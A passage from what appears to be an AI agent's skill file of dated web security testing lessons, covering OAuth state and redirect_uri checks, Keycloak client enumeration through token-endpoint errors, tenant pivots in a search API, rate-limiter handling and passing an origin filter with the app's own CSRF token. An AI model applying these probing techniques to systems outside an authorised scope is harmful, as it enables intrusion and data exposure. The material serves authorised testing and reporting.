without** it: identical answers mean it changes nothing.

**Your own malformed request is a void.** An IdP's hosted UI answers 400 until the full parameter
set is supplied; the corrected shape answers 200. And the hosted UI's own "Create account" link is
the cheapest proof of whether self-registration is enabled.

**A bare HTML 403 is the edge, not the application.** A structured JSON error is the app's own
verdict; a generic `403 Forbidden` page is a filter rejection that says nothing either way.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-2-lessons.md` in this skill folder. The ids:

`L-PAGINATION`, `L-CANONICALHOST`, `L-COUNTDIFF`, `L-OWNERSTR`, `L-OWNERPIVOT`, `L-OWNSCOPE`, `L-OBFUSCATED`, `L-LIBPARAM`, `L-PUBLICID`, `L-SCOPEBOUND`, `L-SAMESPREAD`, `L-CONTROLVOID`, `L-HOSTEDUI`, `L-EDGEDENY`, `L-COUNTPROOF`

<!-- 2026-12 P1-PHASE PART-3 LESSONS -->

## The P1-phase lessons, part 3 (2026-12-01) -- the OAuth route, the cookie, the IdP, the agent's gap

**The trailing-slash form of the same path is the perfect control.** `/login/callback` and
`/login/callback/` are the same application, the same host, the same client_id, the same
redirect_uri, one character apart -- so when they differ, the difference is a **choice on that
route**, not a routing artefact. Pair it with a sibling route that emits the parameters
correctly and the omission becomes a fixable root cause.

**The error-text order reveals what a callback checks.** `?code=X` -> 400, `?code=X&state=` -> 400,
`?code=X&state=anything` -> 401: the callback requires a **non-empty** `state` and then fails on
the code. It checks the **presence** of a `state`, never its value -- and an application that never
issued one has nothing to compare against, so the CSRF binding is **structurally absent**.

**Rule out the cookie-based binding before claiming the parameter is missing.** An app that omits
the OAuth `state` may set a `signature` cookie instead. Test the app's own cookie, its
percent-decoded form, a wrong one and none, against the cookie-less control: if none differs, the
cookie does not participate. (And a cookie value is only the part **before the first `;`** --
sending the attributes makes the test silently prove nothing.)

**Ask the IdP whether it cares.** Compare the client's own stateless authorize URL against the
same URL **plus** a state **plus** a PKCE challenge. If both are accepted identically, the
omission is entirely the application's. The IdP's first gate is usually a **session cookie** --
without it every form answers "cookie not found", which is a void, not a verdict.

**One void cell is reported as a void** -- not averaged in, not dropped silently, and not turned
into a second finding.

**An undemonstrated impact is stated in three places:** the severity line, a "why it is not rated
higher" section, and a "not claimed" list.

**A subagent's candidate is a hypothesis, and its matrix holds the gap.** Re-measure it yourself,
then ask **"what did it never try?"** -- here the callback matrix was entirely cookie-less, and
that untried case was the one alternative that would have refuted the finding.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-3-lessons.md` in this skill folder. The ids:

`L-SIBROUTE`, `L-STATEPRESENCE`, `L-SIGCOOKIE`, `L-COOKIEATTR`, `L-IDPACCEPTS`, `L-VOIDREPORTED`, `L-BOUNDARYSTATED`, `L-AGENTADJUDICATION`

<!-- 2026-12 P1-PHASE PART-4 LESSONS -->

## The P1-phase lessons, part 4 (2026-12-01) -- the config block, the generated client, the exact path

**The runtime config object is the app-s own map of itself.** A Vite build bakes its environment
into the bundle as ONE literal object, and it answers, without a single guess: the app-s own
first-party API base (the path an endpoint list does not contain), the identity provider-s realm,
the SPA-s client id, every feature flag, and the third-party keys. Find it by the ASSIGNMENT and
read that whole region -- it is often the only place the backend base appears, because the rest
of the bundle reaches it through a getter. **An application whose API base is in no endpoint list
is not an application with no API -- it is an application whose API was never looked up.**

**A generated API client enumerates the whole surface in one readable run.** One line per method,
each naming the path, the method and the body shape -- so it is complete, method-accurate,
body-typed, and it shows **which segment is the identifier** (the template literal /api/customer/${t}
names the customer id, i.e. the tenant scope). Read the region; do not reduce it to a set of strings.

**Probe the application-s own paths, not a guessed plural.** A sweep that guesses tries
/api/customers; the app calls /api/customer. And note the trailing slash: GET /backend is the SPA
catch-all, GET /backend/ is the API. That difference must not be flattened.

**A client-side boolean in the user slice is an authorisation surface, until proven otherwise** --
and when no token is obtainable, it is a LEAD WITH ITS REASON, not a finding.

**"No account" is a measurement.** The registration endpoint (200 = enabled, 400 = not), the
direct-access grant-s error text (invalid_grant = it ran, unauthorized_client = it is off,
invalid_client = that client does not exist here), and the master realm-s admin-cli grant. When
all three are closed, the whole authenticated class is a measured VOID -- not a gap.

**Two third-party credentials in one bundle must be judged separately.** A Mapbox pk. token whose
own metadata says usage:pk, and whose account lists answer 404, is a public identifier (VOID); a
tile-server key is judged by the service-s own answer with and without it. And a token published
BY AN IN-SCOPE APPLICATION for the purpose of being sent to a third-party API is probed by making
the application-s own outbound call -- read-only, the app-s own value, no state changed.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-4-lessons.md` in this skill folder. The ids:

`L-CONFIGBLOCK`, `L-GENERATEDCLIENT`, `L-EXACTPATH`, `L-FLAGNOTENFORCED`, `L-SELFREGOFF`

<!-- 2026-12 P1-PHASE PART-5 LESSONS -->

## The P1-phase lessons, part 5 (2026-12-01) -- the search API, the company key, the client-side minimum

**A client-side minimum is not a server-side minimum.** A search UI that refuses to fire below
three characters has two rules and only one of them is on the server -- so a ONE-character query
returns the whole matched corpus (90 documents, 628 585 bytes) with their full text, while the
client never makes that request. **Every limit the UI enforces is a limit to re-check at the API.**

**A parameter that names a tenant is a tenant pivot.** The component read it straight off the page
(`dataset.company`), so `category` IS the company -- and the API served TWO companies from one index
(two 200s, five 404s). **The server validates the category against a list; the list simply contains
every tenant.** The fix is one line: refuse every category except the deployment's own.

**The index may be a view of the published pages, and then it is not a finding** -- so the BROWSER
leg is mandatory for a client-rendered site (a GET answers 200 with a shell and the content arrives
by script).

**The disclosure is "the API is the only route", and it needs three things**: the API's own text
(verbatim, for an exact comparison), the rendered DOM of the document page on EVERY candidate URL
(including the page's own link, the trailing-slash and double-slash variants), **and THE CONTROL** --
the same browser, the same technique, the same host, one page later, on the host's OWN tenant's
document, which MUST render with its text present. **Without the control, "the page was empty" could
just mean "the browser did not render anything".**

**An integrity check must compare the right set of rows.** A file holding six rows (four candidate
URLs, an index page and a control) breaks a `len(rows) == 4` check, and a `max(bytes)` over all rows
compares the control against itself. **Split the rows by role first.**

**A name-space probe is a fixed list, never a loop** -- derived from the target's own naming -- and
the non-existent names are the control that proves the server is VALIDATING the parameter rather
than ignoring it.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-5-lessons.md` in this skill folder. The ids:

`L-QUERYMINIMUM`, `L-CATEGORYPIVOT`, `L-SEARCHISPUBLIC`, `L-SEARCHONLYWAY`, `L-ROWSPLIT`, `L-FIXEDLIST`

<!-- 2026-12 P1-PHASE PART-6 LESSONS -->

## The P1-phase lessons, part 6 (2026-12-01) -- the redirect_uri validation, the cross-client control, and the harness that must be able to say "unvalidated"

**The control must be a DIFFERENT CLIENT ON THE SAME ENDPOINT.** A `200` login page is what a
VALID request also produces, so one request against the subject proves nothing. The control is the
same realm, the same server, the same endpoint, the same request shape -- **only the `client_id`
changes** -- and it is a client whose registered URI you know: the built-in `account` client
**refuses** a bogus URI with a `400 "Invalid parameter: redirect_uri"`, while the subject client
**accepts** it. **And the control needs its own control**: the same `account` client with **its own**
registered URI must return the login page, or the `400` could be a broken probe.

**A permissive answer is only a finding when a near-identical request to a near-identical object is
refused.** The same shape as the existence control for a file read and the null control for an
injection pair. **One control, three classes.**

**A redirect-following client turns a `302` into a silent void.** `urllib.request.urlopen` follows
redirects by default, so a `302` to a host that does not resolve surfaces as **status 0** -- which
reads as "the endpoint is broken" and is really "your client followed the redirect" -- and the
request **leaves for the target**, which may be out of scope. Use an opener that refuses to follow:
`redirect_request` returns `None`. **Then every 3xx is data**: the `Location` is read and never
traversed, and **a `302` is a finding-shaped answer -- the redirect target is the payload.**

**The error text is not always in the body.** A `302` has an EMPTY body, so the message lives in the
`Location` header (`error_description=Missing+parameter%3A+code_challenge_method`). Search
`body + location`. And when the body is an HTML error page, **extract the message from the RENDERED
TEXT** -- a themed page puts it in a `<p>`, an attribute or a `<title>`, and the German theme says
*"Ungültiger Parameter: redirect_uri"* where the English one says *"Invalid parameter:
redirect_uri"*.

**The same page has different markers on different realms.** `passkeys.ftl` in one theme,
`kc-form-login` in another, `id="username"` in a third -- a detector that checks ONE marker
produces a false negative on a sibling realm, which reads exactly like "that one is fine". Detect
with several.

**A zero-printing harness must be proven able to print the positive.** "0 unvalidated clients" is
worthless until the same harness says the opposite on a case where the answer is KNOWN -- here
another report's already-filed finding: a second client, on the same identity provider, in a sibling
realm, already proved to accept any `redirect_uri`. **Every zero a harness prints must be backed by
a run of the same harness on a known-positive.**

**A token endpoint is a client-existence oracle, so a fixed list becomes an inventory.** A Keycloak
token endpoint answers `invalid_client` (the client does not exist), `unauthorized_client` (it
exists, the grant is not allowed) or `invalid_grant` (it exists and the grant ran). So a **fixed
list** of candidate client ids becomes a real client inventory without admin access -- and only the
clients that pass the existence test need the second, more expensive probe.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-6-lessons.md` in this skill folder. The ids:

`L-CROSSCLIENTCONTROL`, `L-LOGINPAGEISNOTVERDICT`, `L-NOREDIRECT`, `L-ERRLOCATION`, `L-THEMEDETECT`, `L-POSITIVECONTROL`, `L-TOKENASEXISTENCEORACLE`

<!-- 2026-12 P1-PHASE PART-7 LESSONS -->

## The P1-phase lessons, part 7 (2026-12-01) -- the two-stage session, the rate limiter as a state changer, and the app's own CSRF flow

**A `200` on the session route is not an authenticated session.** A login that answers `204` and
sets a cookie may only set a **validation session** (user id only) while every data route still
answers `401`. **Read the session-s own flags** (`is_authenticated`, `is_registered`, `role`,
`scope`) -- **not the status code** -- and **read the cookie names**, because they are the
architecture in one line.

**A `429` in one half of a pair voids the pair.** A differential measured across a server-state
change is not a differential: the first request answers `204`, the rate limiter fires, the second
answers `429` -- and the `429` reads exactly like "this address does not exist". **Measure the
limiter first, space the pair inside its window, INTERLEAVE it (A, B, A, B), and repeat it.** When
the window is longer than your time, the honest answer is a **VOID, not a negative**.

**The rate limiter tells you its own window.** A `429` with a `Retry-After: 504` is a measurement:
the limit is seven failed logins and an eight-minute window. And the decider for "is this endpoint
rate-limited?" is **the `429` itself** -- a lockout is a `401` with a lockout message and is a
DIFFERENT (and better) control. **The reportable defect is an endpoint with NO limit at all.**

**The app's own CSRF helper is the way past a global origin filter.** A filter that answers `403`
on EVERY `POST` proves nothing about the route. The application always ships its own way through:
**fetch the CSRF token, keep the cookies, send the token header and the `Origin`** -- and carry
**the same POST without the token** as the control.

**A bundle-s "parameters" are often a library-s option names** -- `html:` in select2 is a render
callback, `html`/`url` in DOMPurify are its configuration. **A candidate parameter counts only when
it is tied to a request construction.**

**An empty body to a REGISTRATION endpoint cannot create anything**, and its rejection names the
schema -- a free oracle. **And the registration route-s own payload is in the bundle**: read it,
do not guess it. **A field the client deliberately DROPS (here `affiliation`) is a field the server
must DERIVE** -- and that is where a mass-assignment test belongs.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-7-lessons.md` in this skill folder. The ids:

`L-VALIDATIONSESSION`, `L-RATELIMITSTATE`, `L-RETRYAHEADER`, `L-RATELIMITDECIDER`, `L-APPCSREFFLOW`, `L-LIBPARAM`, `L-EMPTYBODYWRITE`
